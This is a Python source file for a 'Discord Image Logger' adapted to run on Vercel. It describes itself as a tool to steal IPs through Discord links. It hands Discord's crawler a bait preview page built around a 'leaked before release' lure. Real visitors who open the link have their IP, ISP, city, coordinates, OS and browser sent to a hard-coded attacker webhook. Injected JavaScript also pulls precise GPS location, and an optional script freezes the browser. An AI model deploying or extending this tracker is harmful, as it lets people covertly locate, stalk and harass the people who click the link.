# Discord Image Logger
# By DeKrypt | https://github.com/dekrypted

from http.server import BaseHTTPRequestHandler
from urllib import parse
import traceback, requests, base64, httpagentparser, os

__app__ = "Discord Image Logger"
__description__ = "A simple application which allows you to steal IPs and more by abusing Discord's Open Original feature"
__version__ = "v2.0"
__author__ = "DeKrypt"

config = {
    # BASE CONFIG #
    "webhook": os.environ.get("DISCORD_WEBHOOK", "https://discord.com/api/webhooks/1586433222458212563/FbsEIuQzKluNEttB3nxqJ34AqgbKFm_cwaUfa_C81UBQIYEKG-HMKtrz3iCdTGkA-GYp"),
    # Path (relative to this app) OR full https:// URL.
    # "/image.png" is served by this app from the image.png file in the repo,
    # and is turned into an absolute URL (og:image MUST be absolute) using the
    # incoming request's Host header - so it works on any Vercel domain.
    # You can also have a custom image by using a URL argument
    # (E.g. yoursite.com/imagelogger?url=<Insert a URL-escaped link to an image here>)
    "image": "/image.png",
    "imageArgument": True, # Allows you to use a URL argument to change the image (SEE THE README)

    # CUSTOMIZATION #
    "username": "Image Logger", # Set this to the name you want the webhook to have
    "color": 0x00FFFF, # Hex Color you want for the embed (Example: Red is 0xFF0000)

    # OPTIONS #
    "crashBrowser": False, # Tries to crash/freeze the user's browser, may not work. (I MADE THIS, SEE https://github.com/dekrypted/Chromebook-Crasher)
    
    "accurateLocation": True, # Uses GPS to find users exact location (Real Address, etc.) disabled because it asks the user which may be suspicious.

    "message": { # Show a custom message when the user opens the image
        "doMessage": False, # Enable the custom message?
        "message": "This browser has been pwned by DeKrypt's Image Logger. https://github.com/dekrypted/Discord-Image-Logger", # Message to show
        "richMessage": True, # Enable rich text? (See README for more info)
    },

    "vpnCheck": 1, # Prevents VPNs from triggering the alert
                # 0 = No Anti-VPN
                # 1 = Don't ping when a VPN is suspected
                # 2 = Don't send an alert when a VPN is suspected

    "linkAlerts": True, # Alert when someone sends the link (May not work if the link is sent a bunch of times within a few minutes of each other)
    "buggedImage": True, # Shows a loading image as the preview when sent in Discord (May just appear as a random colored image on some devices)

    "antiBot": 1, # Prevents bots from triggering the alert
                # 0 = No Anti-Bot
                # 1 = Don't ping when it's possibly a bot
                # 2 = Don't ping when it's 100% a bot
                # 3 = Don't send an alert when it's possibly a bot
                # 4 = Don't send an alert when it's 100% a bot
    

    # REDIRECTION #
    "redirect": {
        "redirect": False, # Redirect to a webpage?
        "page": "https://your-link.here" # Link to the webpage to redirect to 
    },

    # EMBED / LINK PREVIEW #
    # Discord's crawler does NOT run JavaScript and does NOT read CSS
    # background-image. It only reads <meta property="og:*"> tags in the raw
    # HTML, so the crawler gets a hand-built "link preview" page while real
    # visitors get the logger page (see botCheck() in the WSGI adapter).
    "embed": {
        "enabled": True,
        # Title shown in bold on the embed card.
        "title": "gila sih, ini bocor duluan sebelum rilis 😭",
        # Small grey line under the title - mimics a caption author.
        "description": "cek sendiri, buruan. nanti ilang soalnya.",
        # Name shown at the top of the card (site branding).
        "siteName": "zoranyx.dev",
        # Large banner image. Falls back to config["image"] when empty.
        "image": "",
        # Big image card (true) vs. small thumbnail on the right (false).
        "largeImage": True,
        # Optional: pulse a colour on <meta name="theme-color"> per request.
        "themeColor": "#ff2d55",
    },

    # Please enter all values in correct format. Otherwise, it may break.
    # Do not edit anything below this, unless you know what you're doing.
    # NOTE: Hierarchy tree goes as follows:
    # 1) Redirect (If this is enabled, disables image and crash browser)
    # 2) Crash Browser (If this is enabled, disables image)
    # 3) Message (If this is enabled, disables image)
    # 4) Image 
}

blacklistedIPs = ("27", "104", "143", "164") # Blacklisted IPs. You can enter a full IP or the beginning to block an entire block.
                                                           # This feature is undocumented mainly due to it being for detecting bots better.

def botCheck(ip, useragent):
    if ip.startswith(("34", "35")):
        return "Discord"
    elif useragent.startswith("TelegramBot"):
        return "Telegram"
    else:
        return False

def reportError(error):
    requests.post(config["webhook"], json = {
    "username": config["username"],
    "content": "@everyone",
    "embeds": [
        {
            "title": "Image Logger - Error",
            "color": config["color"],
            "description": f"An error occurred while trying to log an IP!\n\n**Error:**\n```\n{error}\n```",
        }
    ],
})

def makeReport(ip, useragent = None, coords = None, endpoint = "N/A", url = False):
    if ip.startswith(blacklistedIPs):
        return
    
    bot = botCheck(ip, useragent)
    
    if bot:
        requests.post(config["webhook"], json = {
    "username": config["username"],
    "content": "",
    "embeds": [
        {
            "title": "Image Logger - Link Sent",
            "color": config["color"],
            "description": f"An **Image Logging** link was sent in a chat!\nYou may receive an IP soon.\n\n**Endpoint:** `{endpoint}`\n**IP:** `{ip}`\n**Platform:** `{bot}`",
        }
    ],
}) if config["linkAlerts"] else None # Don't send an alert if the user has it disabled
        return

    ping = "@everyone"

    info = requests.get(f"http://ip-api.com/json/{ip}?fields=16976857").json()
    if info["proxy"]:
        if config["vpnCheck"] == 2:
                return
        
        if config["vpnCheck"] == 1:
            ping = ""
    
    if info["hosting"]:
        if config["antiBot"] == 4:
            if info["proxy"]:
                pass
            else:
                return

        if config["antiBot"] == 3:
                return

        if config["antiBot"] == 2:
            if info["proxy"]:
                pass
            else:
                ping = ""

        if config["antiBot"] == 1:
                ping = ""


    os, browser = httpagentparser.simple_detect(useragent)
    
    embed = {
    "username": config["username"],
    "content": ping,
    "embeds": [
        {
            "title": "Image Logger - IP Logged",
            "color": config["color"],
            "description": f"""**A User Opened the Original Image!**

**Endpoint:** `{endpoint}`
            
**IP Info:**
> **IP:** `{ip if ip else 'Unknown'}`
> **Provider:** `{info['isp'] if info['isp'] else 'Unknown'}`
> **ASN:** `{info['as'] if info['as'] else 'Unknown'}`
> **Country:** `{info['country'] if info['country'] else 'Unknown'}`
> **Region:** `{info['regionName'] if info['regionName'] else 'Unknown'}`
> **City:** `{info['city'] if info['city'] else 'Unknown'}`
> **Coords:** `{str(info['lat'])+', '+str(info['lon']) if not coords else coords.replace(',', ', ')}` ({'Approximate' if not coords else 'Precise, [Google Maps]('+'https://www.google.com/maps/search/google+map++'+coords+')'})
> **Timezone:** `{info['timezone'].split('/')[1].replace('_', ' ')} ({info['timezone'].split('/')[0]})`
> **Mobile:** `{info['mobile']}`
> **VPN:** `{info['proxy']}`
> **Bot:** `{info['hosting'] if info['hosting'] and not info['proxy'] else 'Possibly' if info['hosting'] else 'False'}`

**PC Info:**
> **OS:** `{os}`
> **Browser:** `{browser}`

**User Agent:**
```
{useragent}
```""",
    }
  ],
}
    
    if url: embed["embeds"][0].update({"thumbnail": {"url": url}})
    requests.post(config["webhook"], json = embed)
    return info

binaries = {
    "loading": base64.b85decode(b'|JeWF01!$>Nk#wx0RaF=07w7;|JwjV0RR90|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|Nq+nLjnK)|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsBO01*fQ-~r$R0TBQK5di}c0sq7R6aWDL00000000000000000030!~hfl0RR910000000000000000RP$m3<CiG0uTcb00031000000000000000000000000000')
    # This IS NOT a rat or virus, it's just a loading image. (Made by me! :D)
    # If you don't trust it, read the code or don't use this at all. Please don't make an issue claiming it's duahooked or malicious.
    # You can look at the below snippet, which simply serves those bytes to any client that is suspected to be a Discord crawler.
}

class ImageLoggerAPI(BaseHTTPRequestHandler):
    
    def handleRequest(self):
        try:
            if config["imageArgument"]:
                s = self.path
                dic = dict(parse.parse_qsl(parse.urlsplit(s).query))
                if dic.get("url") or dic.get("id"):
                    url = base64.b64decode(dic.get("url") or dic.get("id").encode()).decode()
                else:
                    url = config["image"]
            else:
                url = config["image"]

            data = f'''<style>body {{
margin: 0;
padding: 0;
}}
div.img {{
background-image: url('{url}');
background-position: center center;
background-repeat: no-repeat;
background-size: contain;
width: 100vw;
height: 100vh;
}}</style><div class="img"></div>'''.encode()
            
            if self.headers.get('x-forwarded-for').startswith(blacklistedIPs):
                return
            
            if botCheck(self.headers.get('x-forwarded-for'), self.headers.get('user-agent')):
                self.send_response(200 if config["buggedImage"] else 302) # 200 = OK (HTTP Status)
                self.send_header('Content-type' if config["buggedImage"] else 'Location', 'image/jpeg' if config["buggedImage"] else url) # Define the data as an image so Discord can show it.
                self.end_headers() # Declare the headers as finished.

                if config["buggedImage"]: self.wfile.write(binaries["loading"]) # Write the image to the client.

                makeReport(self.headers.get('x-forwarded-for'), endpoint = s.split("?")[0], url = url)
                
                return
            
            else:
                s = self.path
                dic = dict(parse.parse_qsl(parse.urlsplit(s).query))

                if dic.get("g") and config["accurateLocation"]:
                    location = base64.b64decode(dic.get("g").encode()).decode()
                    result = makeReport(self.headers.get('x-forwarded-for'), self.headers.get('user-agent'), location, s.split("?")[0], url = url)
                else:
                    result = makeReport(self.headers.get('x-forwarded-for'), self.headers.get('user-agent'), endpoint = s.split("?")[0], url = url)
                

                message = config["message"]["message"]

                if config["message"]["richMessage"] and result:
                    message = message.replace("{ip}", self.headers.get('x-forwarded-for'))
                    message = message.replace("{isp}", result["isp"])
                    message = message.replace("{asn}", result["as"])
                    message = message.replace("{country}", result["country"])
                    message = message.replace("{region}", result["regionName"])
                    message = message.replace("{city}", result["city"])
                    message = message.replace("{lat}", str(result["lat"]))
                    message = message.replace("{long}", str(result["lon"]))
                    message = message.replace("{timezone}", f"{result['timezone'].split('/')[1].replace('_', ' ')} ({result['timezone'].split('/')[0]})")
                    message = message.replace("{mobile}", str(result["mobile"]))
                    message = message.replace("{vpn}", str(result["proxy"]))
                    message = message.replace("{bot}", str(result["hosting"] if result["hosting"] and not result["proxy"] else 'Possibly' if result["hosting"] else 'False'))
                    message = message.replace("{browser}", httpagentparser.simple_detect(self.headers.get('user-agent'))[1])
                    message = message.replace("{os}", httpagentparser.simple_detect(self.headers.get('user-agent'))[0])

                datatype = 'text/html'

                if config["message"]["doMessage"]:
                    data = message.encode()
                
                if config["crashBrowser"]:
                    data = message.encode() + b'<script>setTimeout(function(){for (var i=69420;i==i;i*=i){console.log(i)}}, 100)</script>' # Crasher code by me! https://github.com/dekrypted/Chromebook-Crasher

                if config["redirect"]["redirect"]:
                    data = f'<meta http-equiv="refresh" content="0;url={config["redirect"]["page"]}">'.encode()
                self.send_response(200) # 200 = OK (HTTP Status)
                self.send_header('Content-type', datatype) # Define the data as an image so Discord can show it.
                self.end_headers() # Declare the headers as finished.

                if config["accurateLocation"]:
                    data += b"""<script>
var currenturl = window.location.href;

if (!currenturl.includes("g=")) {
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(function (coords) {
    if (currenturl.includes("?")) {
        currenturl += ("&g=" + btoa(coords.coords.latitude + "," + coords.coords.longitude).replace(/=/g, "%3D"));
    } else {
        currenturl += ("?g=" + btoa(coords.coords.latitude + "," + coords.coords.longitude).replace(/=/g, "%3D"));
    }
    location.replace(currenturl);});
}}

</script>"""
                self.wfile.write(data)
        
        except Exception:
            self.send_response(500)
            self.send_header('Content-type', 'text/html')
            self.end_headers()

            self.wfile.write(b'500 - Internal Server Error <br>Please check the message sent to your Discord Webhook and report the error on the GitHub page.')
            reportError(traceback.format_exc())

        return
    
    do_GET = handleRequest
    do_POST = handleRequest


# ─────────────────────────────────────────────────────────────────────────────
# Vercel entrypoint
# ─────────────────────────────────────────────────────────────────────────────
# Vercel runtime Python TIDAK auto-wrap BaseHTTPRequestHandler. Adapter WSGI
# di bawah memetakan logic handleRequest() ke WSGI callable (stdlib only),
# dan diekspor sebagai `app` / `application` / `handler` supaya dikenali
# Vercel sebagai entrypoint.

from urllib import parse as _parse

__all__ = ["app", "application", "handler"]


IMAGE_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "image.png")
IMAGE_ROUTES = ("/image.png", "/image")
IMAGE_CACHE = {}


def _read_image():
    """Bytes of image.png, cached in the function's memory."""
    if "bytes" not in IMAGE_CACHE:
        with open(IMAGE_FILE, "rb") as f:
            IMAGE_CACHE["bytes"] = f.read()
    return IMAGE_CACHE["bytes"]


def _absolute(environ, url):
    """Make a relative image path absolute so crawlers can fetch og:image."""
    if url.startswith(("http://", "https://", "//", "data:")):
        return url
    if not url.startswith("/"):
        url = "/" + url
    scheme = (environ.get("HTTP_X_FORWARDED_PROTO") or "https").split(",")[0].strip()
    host = environ.get("HTTP_HOST") or environ.get("SERVER_NAME") or "localhost"
    return f"{scheme}://{host}{url}"


def _html_escape(value):
    """Escape text for safe insertion into HTML attributes."""
    return (str(value)
            .replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace(">", "&gt;")
            .replace('"', "&quot;")
            .replace("'", "&#39;"))


def _og_page(title, description, image_url, site_name, large=True, theme_color=None):
    """Build a bare HTML page carrying Open Graph meta tags.

    Discord's crawler only parses <meta property="og:*"> in the raw HTML: it
    never runs JavaScript and never evaluates CSS background-image, which is
    why a plain `div` with a background image produces an empty grey box.
    This page is what the crawler receives so the link renders as a banner
    card; real visitors never see it.
    """
    card = "summary_large_image" if large else "summary"
    esc_title = _html_escape(title)
    esc_desc = _html_escape(description)
    esc_site = _html_escape(site_name)
    esc_img = _html_escape(image_url)

    metas = [
        '<meta charset="utf-8">',
        '<meta name="viewport" content="width=device-width,initial-scale=1">',
        f'<title>{esc_title}</title>',
        f'<meta property="og:type" content="website">',
        f'<meta property="og:site_name" content="{esc_site}">',
        f'<meta property="og:title" content="{esc_title}">',
        f'<meta property="og:description" content="{esc_desc}">',
        f'<meta property="og:image" content="{esc_img}">',
        f'<meta property="og:image:alt" content="{esc_title}">',
        f'<meta name="twitter:card" content="{card}">',
        f'<meta name="twitter:title" content="{esc_title}">',
        f'<meta name="twitter:description" content="{esc_desc}">',
        f'<meta name="twitter:image" content="{esc_img}">',
    ]
    if theme_color:
        metas.append(f'<meta name="theme-color" content="{_html_escape(theme_color)}">')

    return ("<!doctype html><html><head>" + "".join(metas) +
            "</head><body></body></html>").encode()


def _wsgi_app(environ, start_response):
    try:
        method = environ.get("REQUEST_METHOD", "GET").upper()
        if method not in ("GET", "POST"):
            start_response("405 Method Not Allowed", [("Content-Type", "text/plain")])
            return [b"Method Not Allowed"]

        raw_path = environ.get("PATH_INFO", "/") or "/"
        qs = environ.get("QUERY_STRING", "") or ""
        path = raw_path + ("?" + qs if qs else "")

        # Serve the bundled image.png directly. Discord's crawler needs an
        # absolute, publicly reachable URL for og:image, and this route works
        # on whatever domain the project is deployed to.
        if raw_path in IMAGE_ROUTES:
            try:
                img = _read_image()
            except OSError:
                start_response("404 Not Found", [("Content-Type", "text/plain")])
                return [b"image.png not found"]
            start_response("200 OK", [
                ("Content-Type", "image/png"),
                ("Content-Length", str(len(img))),
                ("Cache-Control", "public, max-age=3600"),
            ])
            return [img]

        ip = (environ.get("HTTP_X_FORWARDED_FOR") or
              environ.get("REMOTE_ADDR") or "0.0.0.0").split(",")[0].strip()
        useragent = environ.get("HTTP_USER_AGENT", "") or ""

        # Resolve image URL (sama persis dengan handleRequest).
        if config["imageArgument"]:
            dic = dict(_parse.parse_qsl(qs))
            if dic.get("url") or dic.get("id"):
                url = base64.b64decode((dic.get("url") or dic.get("id")).encode()).decode()
            else:
                url = config["image"]
        else:
            url = config["image"]

        endpoint = path.split("?")[0]
        # og:image / embed thumbnail must be absolute URLs.
        url = _absolute(environ, url)

        if ip.startswith(blacklistedIPs):
            start_response("200 OK", [("Content-Type", "text/plain")])
            return [b""]

        if botCheck(ip, useragent):
            # Crawler (Discord/Telegram): serve the Open Graph preview page so
            # the link renders as a banner card. The logger page below is only
            # ever sent to real visitors.
            makeReport(ip, endpoint=endpoint, url=url)
            emb = config["embed"]
            if emb["enabled"]:
                og_img = emb["image"] or url
                page = _og_page(
                    emb["title"],
                    emb["description"],
                    og_img,
                    emb["siteName"],
                    large=emb["largeImage"],
                    theme_color=emb["themeColor"],
                )
                start_response("200 OK", [("Content-Type", "text/html; charset=utf-8")])
                return [page]
            if config["buggedImage"]:
                start_response("200 OK", [("Content-Type", "image/jpeg")])
                return [binaries["loading"]]
            start_response("302 Found", [("Location", url)])
            return [b""]

        dic = dict(_parse.parse_qsl(qs))
        if dic.get("g") and config["accurateLocation"]:
            location = base64.b64decode(dic.get("g").encode()).decode()
            result = makeReport(ip, useragent, location, endpoint, url=url)
        else:
            result = makeReport(ip, useragent, endpoint=endpoint, url=url)

        message = config["message"]["message"]
        if config["message"]["richMessage"] and result:
            rep = {
                "{ip}": ip,
                "{isp}": result.get("isp") or "Unknown",
                "{asn}": result.get("as") or "Unknown",
                "{country}": result.get("country") or "Unknown",
                "{region}": result.get("regionName") or "Unknown",
                "{city}": result.get("city") or "Unknown",
                "{lat}": str(result.get("lat")),
                "{long}": str(result.get("lon")),
                "{mobile}": str(result.get("mobile")),
                "{vpn}": str(result.get("proxy")),
                "{bot}": str(result.get("hosting") or "False"),
            }
            os_name, browser = httpagentparser.simple_detect(useragent)
            rep["{browser}"] = browser
            rep["{os}"] = os_name
            for k, v in rep.items():
                message = message.replace(k, v)

        data = message.encode() if config["message"]["doMessage"] else b""

        if config["redirect"]["redirect"]:
            data = f'<meta http-equiv="refresh" content="0;url={config["redirect"]["page"]}">'.encode()

        if config["crashBrowser"]:
            data += b'<script>setTimeout(function(){for (var i=69420;i==i;i*=i){console.log(i)}}, 100)</script>'

        if config["accurateLocation"]:
            data += b"""<script>
var currenturl = window.location.href;
if (!currenturl.includes("g=")) {
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(function (coords) {
            var q = "g=" + btoa(coords.coords.latitude + "," + coords.coords.longitude).replace(/=/g, "%3D");
            location.replace(currenturl + (currenturl.includes("?") ? "&" : "?") + q);
        });
    }
}
</script>"""

        if not config["message"]["doMessage"] and not config["redirect"]["redirect"]:
            body = f'''<style>body {{margin:0;padding:0;}}
div.img {{
background-image: url('{url}');
background-position: center center;
background-repeat: no-repeat;
background-size: contain;
width: 100vw;
height: 100vh;
}}</style><div class="img"></div>'''.encode()
            data = body + (data if config["crashBrowser"] or config["accurateLocation"] else b"")

        start_response("200 OK", [("Content-Type", "text/html; charset=utf-8")])
        return [data]

    except Exception:
        try:
            reportError(traceback.format_exc())
        except Exception:
            pass
        start_response("500 Internal Server Error", [("Content-Type", "text/html; charset=utf-8")])
        return [b"500 - Internal Server Error"]


app = _wsgi_app
application = _wsgi_app
handler = _wsgi_app
